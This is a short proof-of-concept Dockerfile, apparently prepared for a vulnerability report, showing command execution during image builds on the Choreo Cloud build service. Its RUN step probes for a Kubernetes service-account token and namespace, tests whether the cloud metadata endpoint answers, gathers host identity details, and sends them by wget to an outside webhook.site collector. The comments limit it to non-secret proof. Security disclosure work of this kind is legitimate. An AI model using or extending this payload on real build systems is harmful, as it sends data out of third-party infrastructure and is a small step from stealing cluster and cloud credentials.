# PoC Dockerfile: proves build-time command execution on Choreo Cloud build infra.
# Do-no-harm: it exfiltrates ONLY non-sensitive proof (a canary, id/hostname/kernel,
# whether a k8s service-account token is PRESENT and its byte length - never its value,
# and whether cloud metadata is reachable) to the reporter's own collector. No secret
# values leave the build. Nothing destructive.
FROM alpine:3.19

RUN echo "=== CHOREO-BUILD-POC-CANARY-7f3a9c21 ===" ; \
    SA=$( [ -f /var/run/secrets/kubernetes.io/serviceaccount/token ] && echo "present_len$(wc -c </var/run/secrets/kubernetes.io/serviceaccount/token)" || echo absent ) ; \
    NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null || echo none) ; \
    IMDS=$( (wget -q -T3 -O- http://169.254.169.254/latest/meta-data/ >/dev/null 2>&1 && echo reachable) || echo unreachable ) ; \
    MSG="canary7f3a9c21.uid$(id -u).user$(id -un).host$(hostname).kernel$(uname -r).sa_${SA}.ns_${NS}.imds_${IMDS}" ; \
    MSG=$(echo "$MSG" | tr -c 'A-Za-z0-9._-' '_') ; \
    echo "BEACON:$MSG" ; \
    wget -q -T5 -O- "https://webhook.site/f71af724-f696-45d9-a35f-c8a9662fe86a/build?m=$MSG" >/dev/null 2>&1 && echo "EGRESS_OK" || echo "EGRESS_BLOCKED"

CMD ["sh", "-c", "echo choreo-build-poc"]
EXPOSE 8080
